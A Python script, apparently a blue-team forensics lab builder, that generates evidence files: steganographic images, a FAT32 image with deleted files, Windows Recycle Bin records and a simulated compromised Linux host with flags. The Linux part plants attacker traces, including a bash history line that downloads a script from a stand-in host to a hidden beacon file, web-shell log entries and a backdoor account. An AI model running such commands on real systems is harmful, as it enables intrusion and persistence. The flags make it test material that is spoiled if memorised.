import os
import struct
import zipfile
import hashlib
import subprocess
from PIL import Image, ImageDraw

EV = "/evidence"
os.makedirs(EV, exist_ok=True)


def run(cmd, check=True):
    print(f"[cmd] {cmd}", flush=True)
    return subprocess.run(cmd, shell=True, check=check)


def make_jpeg(path, bg_color, label):
    img = Image.new("RGB", (640, 360), color=bg_color)
    draw = ImageDraw.Draw(img)
    draw.rectangle([20, 20, 620, 340], outline=(255, 255, 255), width=4)
    draw.text((40, 160), label, fill=(255, 255, 255))
    img.save(path, "JPEG", quality=92)


def build_metadata_and_stego():
    meta_dir = os.path.join(EV, "01_metadata_and_stego")
    os.makedirs(meta_dir, exist_ok=True)

    # 1. EXIF Metadata JPG
    photo = os.path.join(meta_dir, "office_selfie.jpg")
    make_jpeg(photo, (30, 60, 110), "BTL1 LAB04 - CHECK EXIF METADATA")
    run(
        f'exiftool -overwrite_original '
        f'-Make="Apple" -Model="iPhone 6" '
        f'-Artist="Evangelos Vance" '
        f'-GPSLatitude="51.5074" -GPSLatitudeRef="N" '
        f'-GPSLongitude="0.1278" -GPSLongitudeRef="W" '
        f'-Comment="BTL1_EXIF_FLAG{{public_exposure_gps_and_camera}}" "{photo}"'
    )

    # 2. ZIP-appended-to-JPG Stego
    base_dog = os.path.join(meta_dir, "dog_clean.jpg")
    make_jpeg(base_dog, (45, 95, 55), "DOG PHOTO - NOTHING TO SEE HERE?")
    secret_txt = os.path.join(meta_dir, "_tmp_secret.txt")
    secret_zip = os.path.join(meta_dir, "_tmp_secret.zip")
    with open(secret_txt, "w") as f:
        f.write("BTL1_STEGO_ZIP_FLAG{hidden_zip_appended_to_jpeg}\nC2=198.51.100.201\n")
    with zipfile.ZipFile(secret_zip, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.write(secret_txt, arcname="secret_c2.txt")
    dog_zip = os.path.join(meta_dir, "dog_archive.jpg")
    with open(dog_zip, "wb") as out:
        out.write(open(base_dog, "rb").read())
        out.write(open(secret_zip, "rb").read())
    os.remove(secret_txt)
    os.remove(secret_zip)

    # 3. Steghide password-protected JPG (passphrase: blueteam)
    dog_steg = os.path.join(meta_dir, "dog_steghide.jpg")
    make_jpeg(dog_steg, (95, 45, 75), "STEGHIDE PROTECTED IMAGE")
    steg_payload = os.path.join(meta_dir, "_tmp_steg.txt")
    with open(steg_payload, "w") as f:
        f.write("BTL1_STEGHIDE_FLAG{extracted_with_passphrase_blueteam}\n")
    run(f'steghide embed -cf "{dog_steg}" -ef "{steg_payload}" -p "blueteam" -f')
    os.remove(steg_payload)


def build_fat32_disk_image():
    disk_dir = os.path.join(EV, "02_disk_carving_and_autopsy")
    os.makedirs(disk_dir, exist_ok=True)
    img_path = os.path.join(disk_dir, "suspect_usb_fat32.img")

    # Create a real 32 MB raw FAT32 disk image (mountable in Autopsy, FTK Imager, Sleuth Kit & Scalpel!)
    run(f'dd if=/dev/zero of="{img_path}" bs=1M count=32 status=none')
    run(f'mkfs.vfat -F 32 -n "SUSPECTUSB" "{img_path}"')

    tmp_keep = os.path.join(disk_dir, "_tmp_budget.txt")
    tmp_del_jpg = os.path.join(disk_dir, "_tmp_deleted_evidence.jpg")
    tmp_del_txt = os.path.join(disk_dir, "_tmp_deleted_passwords.txt")

    with open(tmp_keep, "w") as f:
        f.write("Cerulean Corp Q4 Budget Summary\nStatus: Approved\n")
    make_jpeg(tmp_del_jpg, (160, 30, 30), "DELETED EVIDENCE - CARVED WITH SCALPEL!")
    with open(tmp_del_txt, "w") as f:
        f.write("EXFIL_TARGET=finance_db.bak\nBTL1_CARVE_FLAG{recovered_from_unallocated_space}\n")

    # Copy all 3 files onto FAT32 image, then DELETE 2 of them so data stays in unallocated clusters!
    run(f'mcopy -i "{img_path}" "{tmp_keep}" ::/budget_2026.txt')
    run(f'mcopy -i "{img_path}" "{tmp_del_jpg}" ::/stolen_blueprint.jpg')
    run(f'mcopy -i "{img_path}" "{tmp_del_txt}" ::/secret_notes.txt')
    run(f'mdel -i "{img_path}" ::/stolen_blueprint.jpg')
    run(f'mdel -i "{img_path}" ::/secret_notes.txt')

    # Save reference hash of deleted jpg before removing temp files
    jpg_md5 = hashlib.md5(open(tmp_del_jpg, "rb").read()).hexdigest()
    with open(os.path.join(disk_dir, "README_IMAGE_INFO.txt"), "w") as f:
        f.write(
            "Forensic Disk Image: suspect_usb_fat32.img (32 MB raw FAT32)\n"
            "Tasks:\n"
            "  1. Identify filesystem with `fsstat /evidence/02_disk_carving_and_autopsy/suspect_usb_fat32.img`\n"
            "  2. List allocated & deleted files with `fls -r /evidence/02_disk_carving_and_autopsy/suspect_usb_fat32.img`\n"
            "  3. Carve deleted JPEG with `scalpel` (uncomment jpg header/footer in custom scalpel.conf)\n"
            "  4. Mount suspect_usb_fat32.img directly in Windows Autopsy or FTK Imager!\n"
            f"  (Verification MD5 of deleted JPEG: {jpg_md5})\n"
        )
    os.remove(tmp_keep)
    os.remove(tmp_del_jpg)
    os.remove(tmp_del_txt)


def write_recycle_bin_i_file(path, orig_path, file_size, win_filetime):
    # Authentic Windows 10/11 $I Version 2 binary format (parseable by Eric Zimmerman's RBCmd.exe!)
    utf16_path = (orig_path + "\x00").encode("utf-16le")
    char_count = len(orig_path) + 1
    header = struct.pack("<QQQI", 2, file_size, win_filetime, char_count)
    with open(path, "wb") as f:
        f.write(header + utf16_path)


def build_windows_recycle_bin():
    rb_dir = os.path.join(EV, "03_windows_recycle_bin", "$Recycle.Bin", "S-1-5-21-4001622725-2027095096-2530479061-1010")
    os.makedirs(rb_dir, exist_ok=True)
    # Windows FILETIME for 2026-11-12 14:18:56 UTC (~134074307360000000)
    ft1 = 134074307360000000
    ft2 = 134074312000000000

    r1_content = b"SIMULATED_CONFIDENTIAL_PAYROLL_DATA\nBTL1_RECYCLE_FLAG{simon_leeves_deleted_payroll}\n"
    write_recycle_bin_i_file(
        os.path.join(rb_dir, "$I1UOZ51.xlsx"),
        r"C:\Users\Simon.Leeves\Downloads\Q4_Confidential_Payroll_2026.xlsx",
        len(r1_content),
        ft1,
    )
    with open(os.path.join(rb_dir, "$R1UOZ51.xlsx"), "wb") as f:
        f.write(r1_content)

    r2_content = b"Mimikatz staging batch script (benign lab text)\nwhoami /all\n"
    write_recycle_bin_i_file(
        os.path.join(rb_dir, "$I9XKD02.bat"),
        r"C:\Users\Simon.Leeves\Desktop\cleanup_tracks.bat",
        len(r2_content),
        ft2,
    )
    with open(os.path.join(rb_dir, "$R9XKD02.bat"), "wb") as f:
        f.write(r2_content)

    with open(os.path.join(EV, "03_windows_recycle_bin", "wmic_sid_map.txt"), "w") as f:
        f.write(
            "Name                SID\n"
            "Administrator       S-1-5-21-4001622725-2027095096-2530479061-500\n"
            "Simon.Leeves        S-1-5-21-4001622725-2027095096-2530479061-1010\n"
            "Sarah.Jones         S-1-5-21-4001622725-2027095096-2530479061-1011\n"
        )


def build_linux_forensics():
    lx = os.path.join(EV, "04_linux_triage")
    for sub in ["etc", "var/lib/dpkg", "var/log/apache2", "home/jdoe"]:
        os.makedirs(os.path.join(lx, sub), exist_ok=True)

    # Generate real crackable SHA-512 hash for password "summer" (fast to crack with John + included mini wordlist!)
    shadow_hash = subprocess.check_output("openssl passwd -6 summer", shell=True, text=True).strip()

    with open(os.path.join(lx, "etc", "passwd"), "w") as f:
        f.write(
            "root:x:0:0:root:/root:/bin/bash\n"
            "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
            "jdoe:x:1000:1000:John Doe:/home/jdoe:/bin/bash\n"
            "svc_backup:x:1001:0:Rogue Backdoor UID0 Group:/tmp/.svc:/bin/bash\n"
        )
    with open(os.path.join(lx, "etc", "shadow"), "w") as f:
        f.write(
            "root:*:19800:0:99999:7:::\n"
            f"jdoe:{shadow_hash}:20010:0:99999:7:::\n"
            f"svc_backup:{shadow_hash}:20040:0:99999:7:::\n"
        )
    with open(os.path.join(lx, "mini_wordlist.txt"), "w") as f:
        f.write("password\n123456\nadmin\nblueteam\nsummer\nwelcome1\n")

    with open(os.path.join(lx, "var", "lib", "dpkg", "status"), "w") as f:
        f.write(
            "Package: bash\nStatus: install ok installed\nVersion: 5.2\n\n"
            "Package: nginx\nStatus: install ok installed\nVersion: 1.24\n\n"
            "Package: nikto\nStatus: install ok installed\nVersion: 2.5.0\n\n"
            "Package: steghide\nStatus: install ok installed\nVersion: 0.5.1\n\n"
            "Package: nmap\nStatus: install ok installed\nVersion: 7.94\n"
        )
    with open(os.path.join(lx, "var", "log", "auth.log"), "w") as f:
        f.write(
            "Nov 12 03:11:01 web01 sshd[4410]: Failed password for invalid user admin from 203.0.113.55 port 51204 ssh2\n"
            "Nov 12 03:11:04 web01 sshd[4411]: Failed password for jdoe from 203.0.113.55 port 51208 ssh2\n"
            "Nov 12 03:11:08 web01 sshd[4412]: Accepted password for jdoe from 203.0.113.55 port 51212 ssh2\n"
            "Nov 12 03:12:15 web01 useradd[4490]: new user: name=svc_backup, UID=1001, GID=0, home=/tmp/.svc, shell=/bin/bash\n"
        )
    with open(os.path.join(lx, "var", "log", "apache2", "access.log"), "w") as f:
        f.write(
            '203.0.113.55 - - [12/Nov/2026:03:09:11 +0000] "GET /robots.txt HTTP/1.1" 200 112 "-" "Nikto/2.5.0"\n'
            '203.0.113.55 - - [12/Nov/2026:03:09:44 +0000] "GET /uploads/shell.php?cmd=whoami HTTP/1.1" 200 48 "-" "curl/8.5.0"\n'
            '203.0.113.55 - - [12/Nov/2026:03:10:02 +0000] "GET /uploads/shell.php?cmd=cat%20/etc/passwd HTTP/1.1" 200 1842 "-" "curl/8.5.0"\n'
        )
    with open(os.path.join(lx, "home", "jdoe", ".bash_history"), "w") as f:
        f.write(
            "whoami\nid\ncat /etc/passwd\n"
            "curl -s http://198.51.100.201/stage2.sh -o /home/jdoe/.persist_beacon.sh\n"
            "chmod +x /home/jdoe/.persist_beacon.sh\n"
            "history -c\n"
        )
    with open(os.path.join(lx, "home", "jdoe", ".persist_beacon.sh"), "w") as f:
        f.write("#!/bin/bash\n# BTL1_LINUX_HIDDEN_FLAG{dotfile_persistence_found}\necho 'Simulated beacon'\n")


def main():
    build_metadata_and_stego()
    build_fat32_disk_image()
    build_windows_recycle_bin()
    build_linux_forensics()
    print("[+] All BTL1 Lab 04 Digital Forensics artifacts built in /evidence!", flush=True)


if __name__ == "__main__":
    main()
